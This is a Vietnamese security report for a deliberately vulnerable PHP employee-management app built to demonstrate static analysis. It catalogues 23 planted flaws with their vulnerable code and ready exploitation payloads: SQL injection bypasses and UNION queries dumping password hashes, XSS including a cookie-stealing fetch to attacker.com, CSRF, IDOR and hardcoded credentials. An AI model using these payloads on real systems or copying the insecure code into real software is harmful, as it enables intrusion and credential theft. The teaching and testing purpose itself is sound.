# VULNERABILITIES.md – Báo cáo lỗ hổng bảo mật

> Tài liệu này liệt kê **toàn bộ lỗ hổng được cố tình tạo ra** trong ứng dụng EMS  
> để phục vụ demo kiểm thử bảo mật tĩnh (SAST).

---

## 1. SQL Injection (CWE-89)

### V-01 – Login SQL Injection
- **File:** `auth/login.php`
- **Dòng:** ~20
- **Mô tả:** Username và password từ POST được nối trực tiếp vào câu lệnh SQL mà không dùng prepared statement.
- **Code lỗi:**
```php
$sql = "SELECT * FROM users WHERE username='" . $username . "' AND password='" . MD5($password) . "'";
```
- **Payload khai thác:**
  - Bypass đăng nhập: `admin' --` (password bất kỳ)
  - Lấy tất cả user: `' OR '1'='1' --`
- **SAST rule:** `php.lang.security.injection.tainted-sql-string`

---

### V-02 – Search SQL Injection (nguy hiểm nhất)
- **File:** `admin/employees/search.php`
- **Dòng:** ~28
- **Mô tả:** Cả keyword và field name đều nối trực tiếp vào query.
- **Code lỗi:**
```php
$exec_sql = "SELECT * FROM employees WHERE " . $field . " LIKE '%" . $keyword . "%' ORDER BY id ASC";
```
- **Payload khai thác:**
  - `' UNION SELECT 1,username,password,email,5,6,7,8,9,10,11,12,13 FROM users-- `
  - `' AND SLEEP(5)--` (Time-based blind)
- **SAST rule:** `php.lang.security.injection.tainted-sql-string`

---

### V-03 – Edit Employee SQL Injection
- **File:** `admin/employees/edit.php`
- **Dòng:** ~35, ~55
- **Mô tả:** GET parameter `id` và tất cả POST fields được nối vào UPDATE query.
- **Code lỗi:**
```php
$sql = "SELECT * FROM employees WHERE id=" . $id;
$update_sql = "UPDATE employees SET full_name='" . $full_name . "' ... WHERE id=" . $post_id;
```
- **Payload khai thác:** Sửa field `notes` thành: `'; UPDATE users SET password=MD5('hacked') WHERE username='admin'; --`

---

### V-04 – Delete Employee SQL Injection
- **File:** `admin/employees/delete.php`
- **Dòng:** ~27, ~35
- **Mô tả:** `$_GET['id']` nối thẳng vào DELETE query. Kẻ tấn công có thể xóa tất cả nhân viên.
- **Code lỗi:**
```php
$delete_sql = "DELETE FROM employees WHERE id=" . $id;
```
- **Payload:** `?id=1 OR 1=1` → Xóa toàn bộ bảng `employees`

---

### V-05 – View Employee SQL Injection (UNION-based)
- **File:** `admin/employees/view.php`
- **Dòng:** ~18
- **Code lỗi:**
```php
$sql = "SELECT * FROM employees WHERE id=" . $id;
```
- **Payload UNION:** `?id=-1 UNION SELECT 1,username,password,email,5,6,7,8,9,10,11,12,13 FROM users--`  
  → Lấy danh sách username + hash mật khẩu của tất cả tài khoản hệ thống.

---

### V-06 – List Filter SQL Injection
- **File:** `admin/employees/list.php`
- **Dòng:** ~20
- **Code lỗi:**
```php
$where .= " AND department='" . $dept_filter . "'";
```
- **Payload:** `?dept=' OR '1'='1` → Bỏ qua filter, lấy tất cả

---

## 2. Cross-Site Scripting – XSS (CWE-79)

### V-07 – XSS Reflected (Search)
- **File:** `admin/employees/search.php`
- **Dòng:** ~55, ~90
- **Mô tả:** Keyword từ GET được echo lại trực tiếp vào HTML không qua `htmlspecialchars()`.
- **Code lỗi:**
```php
echo "Kết quả cho: <strong>\"<?= $keyword ?>\"</strong>";
echo str_ireplace($keyword, '<mark>' . $keyword . '</mark>', $emp['full_name']);
```
- **Payload:** `?q=<script>alert(document.cookie)</script>`

---

### V-08 – XSS Stored (Notes field)
- **File:** `admin/employees/view.php`, `admin/employees/edit.php`
- **Mô tả:** Dữ liệu trong cột `notes` được lưu từ user input và hiển thị lại không escape. JavaScript được lưu vào DB và thực thi với mỗi lần xem trang.
- **Code lỗi:**
```php
<td><?= $emp['notes'] ?></td>
```
- **Payload lưu vào notes:** `<script>fetch('https://attacker.com?c='+document.cookie)</script>`

---

### V-09 – XSS Reflected (Login Error)
- **File:** `auth/login.php`
- **Dòng:** ~47
- **Code lỗi:**
```php
<div class="alert alert-danger"><?= $error ?></div>
```
- Khi `DEBUG_MODE=true`, `$error` chứa nội dung query SQL được phản chiếu vào HTML.

---

### V-10 – DOM XSS
- **File:** `assets/js/main.js`
- **Dòng:** ~28
- **Mô tả:** Đọc URL fragment (`window.location.hash`) và gán vào `innerHTML` mà không sanitize.
- **Code lỗi:**
```javascript
div.innerHTML = msg;   // msg lấy từ URL hash không được sanitize
```
- **Payload:** `http://localhost/webSAST/admin/dashboard.php#msg=<img src=x onerror=alert(1)>`

---

### V-11 – XSS trong URL redirect params
- **File:** `includes/header.php`
- **Dòng:** ~58, ~63
- **Code lỗi:**
```php
<div class="alert alert-success"><?= $_GET['msg'] ?></div>
<div class="alert alert-danger"><?= $_GET['err'] ?></div>
```
- **Payload:** `?msg=<svg onload=alert(1)>`

---

## 3. Hardcoded Credentials (CWE-798)

### V-12 – Hardcoded Database Password
- **File:** `config/db.php`
- **Dòng:** 8-9
- **Mô tả:** Thông tin kết nối DB (user, password) được viết cứng trong source code. Bất kỳ ai có quyền đọc code đều biết credentials.
- **Code lỗi:**
```php
define('DB_USER', 'root');       // HARDCODED
define('DB_PASS', 'root123');    // HARDCODED
```
- **SAST rule:** `generic.secrets.security.detected-db-password`

---

### V-13 – Hardcoded Application Secret
- **File:** `config/db.php`
- **Dòng:** 12
- **Code lỗi:**
```php
define('APP_SECRET', 'S3cr3tK3y_EMS_2024!');  // HARDCODED SECRET KEY
```
- **SAST rule:** `generic.secrets.security.detected-generic-secret`

---

## 4. Broken Access Control (CWE-284)

### V-14 – Admin Pages không kiểm tra Role
- **File:** `admin/dashboard.php`, `admin/users.php`, `admin/audit_log.php`, `admin/employees/*.php`
- **Mô tả:** Tất cả trang admin chỉ kiểm tra `$_SESSION['user_id']` có tồn tại hay không, không kiểm tra `$_SESSION['role'] === 'admin'`. Nhân viên thường có thể truy cập trang Admin chỉ bằng cách nhập URL.
- **URL khai thác:** Đăng nhập bằng `user/user123` → truy cập `http://localhost/webSAST/admin/users.php`

---

### V-15 – IDOR (Insecure Direct Object Reference)
- **File:** `user/profile.php`
- **Dòng:** ~15
- **Mô tả:** Tham số `?id=` không được xác thực quyền sở hữu. User có thể xem và sửa thông tin tài khoản bất kỳ.
- **Code lỗi:**
```php
$view_id = isset($_GET['id']) ? $_GET['id'] : $_SESSION['user_id'];
// Không kiểm tra: $view_id != $_SESSION['user_id'] && role != admin
```
- **Khai thác:** Đăng nhập user → truy cập `?id=1` để sửa tài khoản admin.

---

## 5. No CSRF Protection (CWE-352)

### V-16 – Xóa nhân viên không có CSRF token
- **File:** `admin/employees/delete.php`
- **Mô tả:** Xóa thực hiện qua GET request, không cần form POST, không cần CSRF token.
- **Khai thác:** Nhúng tag ảnh vào trang web khác: `<img src="http://ems.local/admin/employees/delete.php?id=5">`  
  Khi admin xem trang đó, nhân viên ID 5 bị xóa.

---

## 6. No Input Validation (CWE-20)

### V-17 – Không validate dữ liệu form
- **File:** `admin/employees/add.php`, `admin/employees/edit.php`
- **Mô tả:** Không validate:
  - Email format
  - Số điện thoại (chỉ số, độ dài)
  - Salary (phải là số dương)
  - Độ dài chuỗi (buffer overflow logic)
  - Status (phải nằm trong enum cho phép)

---

## 7. Information Disclosure (CWE-200 / CWE-209)

### V-18 – Lộ SQL query khi có lỗi
- **File:** `admin/employees/list.php`, `admin/employees/view.php`, `admin/employees/edit.php`
- **Code lỗi:**
```php
die("Query Error: " . mysqli_error($conn) . "<br>SQL: " . $sql);
```
- Kẻ tấn công biết cấu trúc DB để tối ưu hóa payload SQL Injection.

### V-19 – Lộ phiên bản PHP
- **File:** `includes/footer.php`
- **Code lỗi:**
```php
<span>PHP <?= phpversion() ?></span>
```

### V-20 – Hiển thị password hash trong UI
- **File:** `admin/users.php`
- **Mô tả:** Bảng danh sách user hiển thị cột `password` (MD5 hash) trực tiếp trên giao diện.

---

## 8. Weak Cryptography (CWE-916)

### V-21 – Mật khẩu lưu bằng MD5
- **File:** `auth/login.php`, `admin/users.php`, `user/profile.php`
- **Mô tả:** MD5 là thuật toán hash đã bị phá vỡ từ lâu. Không dùng salt. Toàn bộ mật khẩu có thể crack bằng rainbow table.
- **Code lỗi:**
```php
MD5($password)   // Không salt, thuật toán yếu
```
- **Khuyến nghị:** Dùng `password_hash($password, PASSWORD_BCRYPT)` và `password_verify()`

---

## 9. Session Security (CWE-384)

### V-22 – Session Fixation
- **File:** `auth/login.php`
- **Mô tả:** Không gọi `session_regenerate_id(true)` sau khi đăng nhập thành công → Session fixation attack.

### V-23 – Lưu mật khẩu trong Session
- **File:** `auth/login.php`
- **Dòng:** ~35
- **Code lỗi:**
```php
$_SESSION['password'] = $password;  // Lưu plaintext password trong session
```

---

## Tóm tắt bảng lỗ hổng

| ID | Loại lỗ hổng | Mức độ | File chính |
|----|-------------|--------|-----------|
| V-01 | SQL Injection (Login) | 🔴 Critical | `auth/login.php` |
| V-02 | SQL Injection (Search/UNION) | 🔴 Critical | `employees/search.php` |
| V-03 | SQL Injection (Edit) | 🔴 Critical | `employees/edit.php` |
| V-04 | SQL Injection (Delete) | 🔴 Critical | `employees/delete.php` |
| V-05 | SQL Injection (View/UNION) | 🔴 Critical | `employees/view.php` |
| V-06 | SQL Injection (Filter) | 🟠 High | `employees/list.php` |
| V-07 | XSS Reflected (Search) | 🟠 High | `employees/search.php` |
| V-08 | XSS Stored (Notes) | 🟠 High | `employees/view.php` |
| V-09 | XSS Reflected (Login) | 🟡 Medium | `auth/login.php` |
| V-10 | DOM XSS | 🟡 Medium | `assets/js/main.js` |
| V-11 | XSS in URL params | 🟡 Medium | `includes/header.php` |
| V-12 | Hardcoded DB Password | 🔴 Critical | `config/db.php` |
| V-13 | Hardcoded App Secret | 🟠 High | `config/db.php` |
| V-14 | Broken Access Control | 🔴 Critical | `admin/*.php` |
| V-15 | IDOR | 🟠 High | `user/profile.php` |
| V-16 | No CSRF Protection | 🟡 Medium | Multiple |
| V-17 | No Input Validation | 🟡 Medium | `employees/add.php` |
| V-18 | SQL Error Disclosure | 🟡 Medium | Multiple |
| V-19 | PHP Version Disclosure | 🟢 Low | `includes/footer.php` |
| V-20 | Password Hash Disclosure | 🟠 High | `admin/users.php` |
| V-21 | Weak MD5 Hashing | 🔴 Critical | Multiple |
| V-22 | Session Fixation | 🟠 High | `auth/login.php` |
| V-23 | Password in Session | 🟠 High | `auth/login.php` |

---

> **Tổng cộng: 23 lỗ hổng** – 6 Critical | 8 High | 7 Medium | 2 Low
